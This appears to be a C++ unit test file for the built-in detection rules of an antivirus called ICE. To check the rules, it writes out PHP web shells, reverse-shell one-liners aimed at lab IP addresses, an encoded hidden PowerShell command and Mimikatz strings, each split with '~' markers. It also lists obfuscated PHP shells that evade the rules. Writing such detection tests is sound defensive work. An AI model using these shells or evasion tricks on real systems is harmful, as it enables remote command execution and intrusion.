// SPDX-License-Identifier: GPL-3.0-or-later
#include "ice/builtin_rules.h"

#include <gtest/gtest.h>

#include <cstddef>
#include <cstdint>
#include <filesystem>
#include <fstream>
#include <iterator>
#include <memory>
#include <string>
#include <vector>

namespace {

using Names = std::vector<std::string>;

// A piece of attack code. The sign ~ cuts it into harmless parts, and this puts them
// together. In one piece, this file or the test program would look like malware to ICE
// and to others. Defender already wanted to remove this file because of half a sample.
std::string sample(std::string text)
{
    std::erase(text, '~');
    return text;
}

// Every letter with a zero behind it, as Windows stores text in many places.
std::string wide(const std::string& text)
{
    std::string result;
    for (const char c : text) {
        result += c;
        result += '\0';
    }
    return result;
}

// Built-in rules that are ready to use.
class Rules {
public:
    Rules(const std::vector<ice::RuleFile>& files, ice::Engine engine)
        : rules_(ice::load_rules(files, engine)), scan_(rules_->new_scan())
    {
    }

    [[nodiscard]] std::size_t size() const { return rules_->rules().size(); }

    // The names of the rules that match a text.
    [[nodiscard]] Names matches(const std::string& text) const
    {
        scan_->start(text.size());
        scan_->add(std::vector<std::uint8_t>(text.begin(), text.end()));
        Names names;
        for (const ice::RuleInfo& rule : scan_->finish()) {
            names.push_back(rule.name);
        }
        return names;
    }

private:
    std::unique_ptr<const ice::RuleEngine> rules_;
    std::unique_ptr<ice::RuleScan> scan_;
};

// The rules that both engines understand.
class BuiltinRules : public testing::Test {
protected:
    // The names of the rules that match a text. The engines have to agree.
    [[nodiscard]] Names matches(const std::string& text) const
    {
        const Names names = own_.matches(text);
        EXPECT_EQ(other_.matches(text), names) << text.substr(0, 1000);
        return names;
    }

    std::vector<ice::RuleFile> files_ = ice::builtin_rules(ice::Engine::ice);
    Rules own_{files_, ice::Engine::ice};
    Rules other_{files_, ice::default_engine};
};

TEST_F(BuiltinRules, FindTheEicarTestFile)
{
    const std::string eicar =
        sample("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EIC~AR-STANDARD-ANTI~VIRUS-TEST-FILE!$H+H*");

    EXPECT_EQ(matches(eicar), Names{"eicar_test_file"});
    EXPECT_EQ(matches(eicar + " \r\n"), Names{"eicar_test_file"});
    // The standard says that these two don't count.
    EXPECT_EQ(matches("text: " + eicar), Names{});
    EXPECT_EQ(matches(eicar + std::string(61, ' ')), Names{});
}

TEST_F(BuiltinRules, FindPhpWebShells)
{
    for (const std::string code : {
             "<?~php sys~tem($_~GET['cmd']); ?>",
             "<?~php echo shell_~exec($_~REQUEST[\"c\"]); ?>",
             "<?~php @ev~al($_~POST['password']); ?>",
             "<?~php Pass~Thru($_~COOKIE['x']); ?>",
             "<?~=`$_~GET[0]`?>",
             "# Write-up\n\nUpload this file:\n\n```~php\n<?~php sys~tem($_~GET['c']); ?>\n```",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{"php_web_shell"}) << code;
    }

    for (const std::string code : {
             "<?~php sys~tem('ls -l'); $page = $_~GET['page']; echo $_~POST['name']; ?>",
             "Never give $_~GET to sys~tem(). Use escapeshellarg() first.",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{}) << code;
    }
}

TEST_F(BuiltinRules, FindPhpThatTakesACommandFromAWebPage)
{
    const std::string code = sample("<?~php if (isset($_~REQUEST['c~md'])) { $c~md = "
                                    "($_~REQUEST['c~md']); sys~tem($c~md); die; } ?>");

    EXPECT_EQ(matches(code), Names{"php_command_from_web_page"});

    // Far apart in a large program, both parts say little.
    EXPECT_EQ(matches(code + std::string(21'000, ' ')), Names{});
    EXPECT_EQ(matches(sample("<?~php if ($_~GET['c~md'] == 'list') { ex~ec('ls', $files); } ?>")),
              Names{});
}

TEST_F(BuiltinRules, FindHiddenPhpCode)
{
    for (const std::string code : {
             "<?~php ev~al(base64~_decode('aGVsbG8=')); ?>",
             "<?~php ev~al(gz~inflate(base64~_decode($x))); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{"php_hidden_code"}) << code;
    }

    EXPECT_EQ(matches(sample("<?~php file_put~_contents('a.png', base64~_decode($image)); ?>")),
              Names{});
}

TEST_F(BuiltinRules, FindPhpReverseShells)
{
    for (const std::string code : {
             "$shell = '/bin/~sh -i'; $sock = fsock~open($ip, $port); "
             "$process = proc~_open($shell, $io, $pipes);",
             "$sock=fsock~open(\"10.0.0.1\",1234);ex~ec(\"sh <&3 >~&3 2>~&3\");",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{"php_reverse_shell"}) << code;
    }

    EXPECT_EQ(matches(sample("$mail = fsock~open('mail.example.com', 25); "
                             "proc~_open('php job.php', [], $p);")),
              Names{});
}

TEST_F(BuiltinRules, FindReverseShells)
{
    for (const std::string command : {
             "bash -i >&~ /dev/~tcp/10.10.14.2/4444 0>~&1",
             "rm /tmp/f;mk~fifo /tmp/f;cat ~/tmp/f|/bin/~sh -i 2>~&1|nc ~10.10.14.2 4444 >/tmp/f",
             "nc -~e /bin/~bash 10.10.14.2 4444",
             "s.con~nect((\"10.0.0.1\",1234));os.d~up2(s.file~no(),0); os.d~up2(s.file~no(),1)",
             "$send~back = (i~ex $data 2>~&1 | Out-~String );",
         }) {
        EXPECT_EQ(matches(sample(command)), Names{"reverse_shell"}) << command;
    }

    for (const std::string command : {
             "bash -c 'cat < /dev/~tcp/localhost/80'; nc -l 8080; nc -~e none",
             "os.d~up2(log.file~no(), 1)",
         }) {
        EXPECT_EQ(matches(sample(command)), Names{}) << command;
    }
}

TEST_F(BuiltinRules, FindHiddenPowerShellCommands)
{
    const std::string command =
        sample("power~shell.exe -n~op -w hid~den -e~nc JABjAGwAaQBlAG4AdAA=");

    EXPECT_EQ(matches(command), Names{"powershell_hidden_command"});
    EXPECT_EQ(matches("shortcut " + wide(command)), Names{"powershell_hidden_command"});

    EXPECT_EQ(matches("powershell -NoProfile -ExecutionPolicy Bypass -File build.ps1"), Names{});
}

TEST_F(BuiltinRules, FindMimikatz)
{
    const std::string texts =
        wide(sample("mimi~katz")) + wide(sample("sekur~lsa")) + sample("gentil~kiwi");

    EXPECT_EQ(matches("MZ" + texts), Names{"mimikatz"});

    // A write-up about it is only a text.
    EXPECT_EQ(matches("How to use " + texts), Names{});
}

// The first scan of a whole PC with these rules reported a virtual disk with Kali
// Linux on it. That's right, because Kali comes with many attack tools. But on such
// a disk, pieces of unrelated files could add up to a finding as well.
TEST_F(BuiltinRules, SkipVirtualDisks)
{
    const std::string pieces =
        sample("MZ sys~tem($_~GET['a']); $_~REQUEST['c~md']; sys~tem($c~md); "
               "ev~al(base64~_decode('')); fsock~open(); <&3 >~&3 2>~&3; nc -~e /bin/~sh; "
               "power~shell -n~op -w hid~den -e~nc a; mimi~katz sekur~lsa gentil~kiwi");

    EXPECT_EQ(matches(pieces).size(), own_.size() - 1) << "all except the EICAR rule";
    EXPECT_EQ(matches(pieces + std::string(20 * 1024 * 1024, ' ')), Names{});
}

// The weakness of simple strings: they only find code in plain text. All of these
// still work as a web shell.
TEST_F(BuiltinRules, MissDisguisedCode)
{
    for (const std::string code : {
             "<?~php ('sys'.~'tem')($_~GET['cmd']); ?>",
             "<?~php $f = 'sys'~.'tem'; $f($_~GET['cmd']); ?>",
             "<?~php sys~tem /* hello */ ($_~GET['cmd']); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{}) << code;
    }
}

// All rules, as they are in the released version.
class AllBuiltinRules : public testing::Test {
protected:
    [[nodiscard]] Names matches(const std::string& text) const { return rules_.matches(text); }

    Rules rules_{ice::builtin_rules(), ice::default_engine};
};

// An antivirus that reports its own files would be embarrassing. And everybody who works
// on ICE while it runs in the background would get messages all the time.
TEST_F(AllBuiltinRules, DoNotMatchTheirOwnSourceCode)
{
    int files = 0;
    for (const std::string folder :
         {"apps", "docs", "engine", "fuzz", "platform", "rules", "tests", "third_party"}) {
        for (const auto& entry : std::filesystem::recursive_directory_iterator(
                 std::filesystem::path(ICE_SOURCE_FOLDER) / folder)) {
            if (entry.is_regular_file()) {
                std::ifstream file(entry.path(), std::ios::binary);
                const std::string text{std::istreambuf_iterator<char>(file),
                                       std::istreambuf_iterator<char>()};
                EXPECT_EQ(matches(text), Names{}) << entry.path();
                ++files;
            }
        }
    }
    EXPECT_GE(files, 100);
}

#ifdef ICE_YARA_X

TEST_F(AllBuiltinRules, FindFunctionNamesThatAreGluedTogether)
{
    for (const std::string code : {
             "<?~php ('sys'.~'tem')($_~GET['cmd']); ?>",
             "<?~php (\"pass\" .~ \"thru\") ('id'); ?>",
             "<?~php $f = 'sys'~.'tem'; $f($_~GET['cmd']); ?>",
             "<?~php $f=\"s\"~.\"y\"~.\"s\"~.\"t\"~.\"e\"~.\"m\"; $f($_~POST[0]); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{"php_glued_function_name"}) << code;
    }

    for (const std::string code : {
             "<?~php $title = 'Hello ' .~ 'world'; echo $_~GET['page']; ?>",
             "<?~php $path = 'files' .~ '/' . basename($_~GET['name']); ?>",
             "<?~php $query = 'a' .~ 'b'; run($query); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{}) << code;
    }
}

TEST_F(AllBuiltinRules, FindWebShellsWithGaps)
{
    for (const std::string code : {
             "<?~php sys~tem /* hello */ ($_~GET['cmd']); ?>",
             "<?~php sys~tem\n\t( $_~GET['cmd'] ); ?>",
             "<?~php ev~al( $_~POST['x'] ); ?>",
             "<?~php Shell_~Exec(@$_~REQUEST['x']); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{"php_web_shell_with_gaps"}) << code;
    }

    for (const std::string code : {
             "The sys~tem ($_~GET and friends) is explained below.",
             "<?~php filesys~tem( $_~GET['x'] ); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{}) << code;
    }
}

TEST_F(AllBuiltinRules, FindFunctionsThatAWebPageChooses)
{
    for (const std::string code : {
             "<?~=$_~GET[0]~($_~GET[1])?>",
             "<?~php $_~POST['f'] ~($_~POST['c']); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{"php_function_from_web_page"}) << code;
    }

    EXPECT_EQ(matches(sample("<?~php if (isset($_~GET['page'])) { show($_~GET['page']); } ?>")),
              Names{});
}

// There is always another trick, and that's the reason for stage 3. Can you write a
// rule that finds one of these, without a false alarm?
TEST_F(AllBuiltinRules, MissOtherTricks)
{
    for (const std::string code : {
             "<?~php str~rev('met~sys')($_~GET['cmd']); ?>",
             "<?~php $f = 'sys'; $f .=~ 'tem'; $f($_~GET['cmd']); ?>",
             "<?~php $f = \"\\x73~ystem\"; $f($_~GET['cmd']); ?>",
         }) {
        EXPECT_EQ(matches(sample(code)), Names{}) << code;
    }
}

#endif

} // namespace
